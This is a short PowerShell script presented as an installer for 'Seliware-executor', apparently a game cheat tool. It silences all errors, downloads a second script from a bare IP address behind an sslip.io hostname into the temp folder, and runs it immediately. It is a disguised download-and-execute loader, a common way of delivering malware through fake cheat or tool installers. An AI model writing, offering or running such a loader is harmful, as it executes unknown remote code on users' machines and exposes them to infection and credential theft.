# Seliware-executor installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Seliware-executor loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Seliware-executor.ps1' -OutFile $p
& $p
